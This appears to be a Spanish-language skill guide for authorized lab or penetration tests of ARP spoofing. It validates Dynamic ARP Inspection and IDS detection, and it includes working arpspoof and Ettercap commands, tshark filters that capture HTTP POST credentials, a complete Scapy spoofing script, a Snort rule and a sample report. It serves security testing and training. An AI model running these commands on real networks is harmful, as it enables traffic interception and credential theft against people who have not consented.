---
name: simulacion-de-ataque-de-suplantacion-arp
description: Simule ataques de suplantación ARP y envenenamiento de caché en entornos de laboratorio o pruebas de penetración autorizadas utilizando arpspoof, Ettercap y Scapy para demostrar el riesgo de intermediario (MitM) y validar Dynamic ARP Inspection, seguridad de puertos y detecciones de monitoreo de red. Úsese al comprobar si switches, IDS/IPS o un SIEM detectan suplantación ARP bajo autorización escrita; no utilizar en redes de producción sin aprobación explícita.
domain: cybersecurity
subdomain: network-security
tags:
- seguridad-de-red
- suplantacion-arp
- mitm
- ettercap
- ataque-capa-2
nist_csf:
- PR.IR-01
- DE.CM-01
- ID.AM-03
- PR.DS-02
mitre_attack:
- T1046
- T1040
- T1557
- T1071
---

# Simulación de ataque de suplantación ARP

## Cuándo utilizarlo

- Al comprobar si los switches y la infraestructura de red implementan correctamente Dynamic ARP Inspection (DAI).
- Al demostrar riesgos de ataque de intermediario (man-in-the-middle) a las partes interesadas durante evaluaciones de seguridad autorizadas.
- Al validar que las herramientas de monitoreo de red (IDS/IPS, SIEM) detecten intentos de envenenamiento de caché ARP.
- Al evaluar la eficacia de los controles de seguridad de puertos, 802.1X y segmentación de VLAN.
- Al capacitar a analistas SOC para reconocer indicadores de suplantación ARP en el tráfico de red.

**No utilizar** en redes de producción sin autorización explícita por escrito y un plan de reversión, en redes que transporten tráfico crítico o de seguridad vital, ni como vector de ataque de denegación de servicio.

## Requisitos previos

- Autorización escrita que especifique los segmentos de red dentro del alcance para la simulación de suplantación ARP.
- Kali Linux o distribución similar de pruebas de penetración con `arpspoof`, `Ettercap` y `Scapy` instalados.
- Acceso directo de Capa 2 al segmento de red objetivo (misma VLAN que los hosts objetivo).
- Conocimientos de reenvío IP y capacidad para habilitar o deshabilitar el reenvío de paquetes en la máquina atacante.
- Wireshark o `tcpdump` para capturar tráfico y verificar la intercepción.
- Entorno de laboratorio aislado o ventana de pruebas aprobada en producción.

> **Aviso legal:** Esta habilidad es solo para pruebas de seguridad autorizadas y fines educativos. El uso no autorizado contra sistemas que no sean de su propiedad o para los cuales no tenga permiso escrito es ilegal y puede violar las leyes sobre fraude informático.

## Flujo de trabajo

### Paso 1: Enumerar el segmento de red objetivo

```bash
# Discover hosts on the local subnet
nmap -sn -PR 192.168.1.0/24 -oG arp_discovery.txt

# Identify the default gateway
ip route show default
# Output: default via 192.168.1.1 dev eth0

# Identify target hosts and their MAC addresses
arp-scan -l -I eth0

# Verify the current ARP table
arp -a

# Note the gateway IP (192.168.1.1) and target host IP (192.168.1.50)
# Record their legitimate MAC addresses for verification and cleanup
```

### Paso 2: Habilitar el reenvío IP

```bash
# Enable IPv4 forwarding to relay packets between victim and gateway
sudo sysctl -w net.ipv4.ip_forward=1

# Verify forwarding is enabled
cat /proc/sys/net/ipv4/ip_forward
# Should output: 1

# Optionally prevent ICMP redirects that could alert the victim
sudo sysctl -w net.ipv4.conf.all.send_redirects=0
sudo sysctl -w net.ipv4.conf.eth0.send_redirects=0
```

### Paso 3: Ejecutar suplantación ARP con arpspoof

```bash
# Spoof the gateway to the target (tell target we are the gateway)
sudo arpspoof -i eth0 -t 192.168.1.50 -r 192.168.1.1

# In a separate terminal, spoof the target to the gateway (bidirectional)
sudo arpspoof -i eth0 -t 192.168.1.1 -r 192.168.1.50

# Alternative: Use Ettercap for unified bidirectional spoofing
sudo ettercap -T -q -i eth0 -M arp:remote /192.168.1.50// /192.168.1.1//
```

### Paso 4: Capturar y analizar el tráfico interceptado

```bash
# Capture all traffic flowing through the attacker machine
sudo tcpdump -i eth0 -w mitm_capture.pcap host 192.168.1.50

# Use tshark to capture HTTP credentials in real-time
sudo tshark -i eth0 -Y "http.request.method == POST" \
  -T fields -e ip.src -e http.host -e http.request.uri -e urlencoded-form.value

# Capture DNS queries from the victim
sudo tshark -i eth0 -Y "dns.qry.name and ip.src == 192.168.1.50" \
  -T fields -e frame.time -e dns.qry.name

# Use Ettercap with password collection filters
sudo ettercap -T -q -i eth0 -M arp:remote /192.168.1.50// /192.168.1.1// \
  -w ettercap_capture.pcap
```

### Paso 5: Demostrar el impacto con Scapy (paquetes ARP personalizados)

```python
#!/usr/bin/env python3
"""ARP spoofing demonstration using Scapy for authorized security testing."""

from scapy.all import Ether, ARP, sendp, srp, conf
import time
import sys

conf.verb = 0

def get_mac(ip, iface="eth0"):
    """Resolve IP to MAC address via ARP request."""
    ans, _ = srp(Ether(dst="ff:ff:ff:ff:ff:ff") / ARP(pdst=ip),
                 timeout=2, iface=iface)
    if ans:
        return ans[0][1].hwsrc
    return None

def spoof(target_ip, spoof_ip, target_mac, iface="eth0"):
    """Send spoofed ARP reply to target."""
    packet = ARP(op=2, pdst=target_ip, hwdst=target_mac, psrc=spoof_ip)
    sendp(Ether(dst=target_mac) / packet, iface=iface, verbose=False)

def restore(target_ip, gateway_ip, target_mac, gateway_mac, iface="eth0"):
    """Restore legitimate ARP entries."""
    packet = ARP(op=2, pdst=target_ip, hwdst=target_mac,
                 psrc=gateway_ip, hwsrc=gateway_mac)
    sendp(Ether(dst=target_mac) / packet, iface=iface, count=5, verbose=False)

if __name__ == "__main__":
    target_ip = "192.168.1.50"
    gateway_ip = "192.168.1.1"
    iface = "eth0"

    target_mac = get_mac(target_ip, iface)
    gateway_mac = get_mac(gateway_ip, iface)

    if not target_mac or not gateway_mac:
        print("[!] Could not resolve MAC addresses. Exiting.")
        sys.exit(1)

    print(f"[*] Target: {target_ip} ({target_mac})")
    print(f"[*] Gateway: {gateway_ip} ({gateway_mac})")
    print("[*] Starting ARP spoofing... Press Ctrl+C to stop.")

    try:
        packets_sent = 0
        while True:
            spoof(target_ip, gateway_ip, target_mac, iface)
            spoof(gateway_ip, target_ip, gateway_mac, iface)
            packets_sent += 2
            print(f"\r[*] Packets sent: {packets_sent}", end="")
            time.sleep(1)
    except KeyboardInterrupt:
        print("\n[*] Restoring ARP tables...")
        restore(target_ip, gateway_ip, target_mac, gateway_mac, iface)
        restore(gateway_ip, target_ip, gateway_mac, target_mac, iface)
        print("[*] ARP tables restored. Exiting.")
```

### Paso 6: Verificar la detección y realizar limpieza

```bash
# On the target machine, check for ARP cache poisoning indicators
arp -a | grep 192.168.1.1
# If spoofed, the gateway MAC will match the attacker's MAC

# Check IDS/SIEM for ARP spoofing alerts
# Snort rule that should trigger:
# alert arp any any -> any any (msg:"ARP Spoof Detected"; arp.opcode:2;
#   threshold:type both, track by_src, count 30, seconds 10; sid:1000010;)

# Stop the attack and restore ARP tables
# Ctrl+C on arpspoof/ettercap sessions

# Disable IP forwarding
sudo sysctl -w net.ipv4.ip_forward=0

# Manually restore ARP entries on affected hosts (if needed)
# On target: arp -d 192.168.1.1 && ping -c 1 192.168.1.1
# On gateway: arp -d 192.168.1.50 && ping -c 1 192.168.1.50

# Verify legitimate MAC addresses are restored
arp -a
```

## Conceptos clave

| Término | Definición |
|---------|------------|
| **Envenenamiento de caché ARP** | Técnica de enviar respuestas ARP fraudulentas para asociar la dirección MAC del atacante con la dirección IP de otro host en la caché ARP del objetivo. |
| **ARP gratuito** | Respuesta ARP enviada sin una solicitud correspondiente, utilizada por herramientas de suplantación ARP para actualizar la caché ARP de un objetivo con entradas falsas. |
| **Dynamic ARP Inspection (DAI)** | Función de seguridad a nivel de switch que valida paquetes ARP contra la base de datos de enlaces de DHCP snooping y descarta el tráfico ARP no válido. |
| **Reenvío IP** | Ajuste del kernel que permite a un host reenviar paquetes entre interfaces de red, necesario para la intercepción transparente de intermediario (MitM). |
| **DHCP Snooping** | Función de seguridad del switch que construye una tabla de enlaces de confianza IP-MAC-puerto, sirviendo como base para la validación DAI. |

## Herramientas y sistemas

- **arpspoof (suite dsniff)**: herramienta simple de línea de comandos que envía respuestas ARP falsificadas de forma continua para redirigir tráfico entre dos objetivos.
- **Ettercap**: suite integral para ataques de intermediario (MitM) con soporte para suplantación ARP, suplantación DNS, filtrado de contenido y captura de credenciales.
- **Scapy**: librería de manipulación de paquetes en Python para crear paquetes ARP personalizados con control total sobre todos los campos de encabezado.
- **arp-scan**: herramienta de escaneo de red que envía solicitudes ARP para descubrir todos los hosts en un segmento de red local.
- **Wireshark**: analizador de paquetes para verificar el éxito de la suplantación ARP y capturar tráfico interceptado para análisis.

## Escenarios comunes

### Escenario: Pruebas de eficacia de Dynamic ARP Inspection en switches empresariales

**Contexto**: un equipo de red desplegó Cisco DAI en todos los switches de capa de acceso y necesita validar que los intentos de suplantación ARP se detecten y bloqueen correctamente. La prueba está autorizada en una VLAN dedicada (VLAN 100) con tres hosts de prueba y una máquina atacante conectados al mismo switch.

**Enfoque**:
1. Documentar las tablas ARP base en todos los hosts y los enlaces legítimos MAC-IP en la base de datos de DHCP snooping.
2. Ejecutar `arpspoof` desde la máquina atacante apuntando a la puerta de enlace predeterminada y a una estación de trabajo de prueba.
3. Verificar que el switch descarte paquetes ARP suplantados comprobando las estadísticas de DAI: `show ip arp inspection statistics vlan 100`.
4. Confirmar que la caché ARP de la estación de trabajo de prueba siga mostrando la dirección MAC legítima de la puerta de enlace.
5. Deshabilitar temporalmente DAI en la VLAN de prueba y repetir el ataque para confirmar que tiene éxito sin el control.
6. Volver a habilitar DAI y documentar los resultados que demuestren la eficacia del control.
7. Verificar que se hayan generado alertas IDS tanto para los intentos bloqueados como para los no bloqueados.

**Errores comunes**:
- Ejecutar suplantación ARP en una VLAN sin DAI e interrumpir accidentalmente tráfico legítimo.
- Olvidar habilitar el reenvío IP, provocando una denegación de servicio en lugar de una intercepción transparente.
- No restaurar las tablas ARP tras las pruebas, dejando a los hosts con entradas obsoletas en caché.
- Realizar pruebas en un puerto troncal (trunk) en lugar de un puerto de acceso, afectando potencialmente a múltiples VLAN.

## Formato de salida

```
## ARP Spoofing Simulation Report

**Test ID**: NET-ARP-001
**Date**: 2024-03-15 14:00-15:00 UTC
**Target VLAN**: VLAN 100 (192.168.1.0/24)
**Attacker**: 192.168.1.99 (AA:BB:CC:DD:EE:FF)
**Target**: 192.168.1.50 (00:11:22:33:44:55)
**Gateway**: 192.168.1.1 (00:AA:BB:CC:DD:01)

### Test Results

| Test | DAI Status | ARP Spoof Result | Traffic Intercepted |
|------|------------|-------------------|---------------------|
| Test 1 | Enabled | Blocked (switch dropped 847 packets) | No |
| Test 2 | Disabled | Successful (target ARP cache poisoned) | Yes - 23 HTTP sessions |
| Test 3 | Re-enabled | Blocked | No |

### Detection Coverage
- DAI: PASS - Dropped all spoofed ARP replies when enabled
- IDS (Snort): PASS - Generated alert SID:1000010 within 15 seconds
- SIEM: PASS - Alert correlated and escalated within 2 minutes

### Recommendations
1. Maintain DAI enabled on all access VLANs (currently disabled on VLANs 200, 210)
2. Enable DHCP snooping rate limiting to prevent DHCP starvation attacks
3. Deploy 802.1X port authentication to complement ARP inspection
```
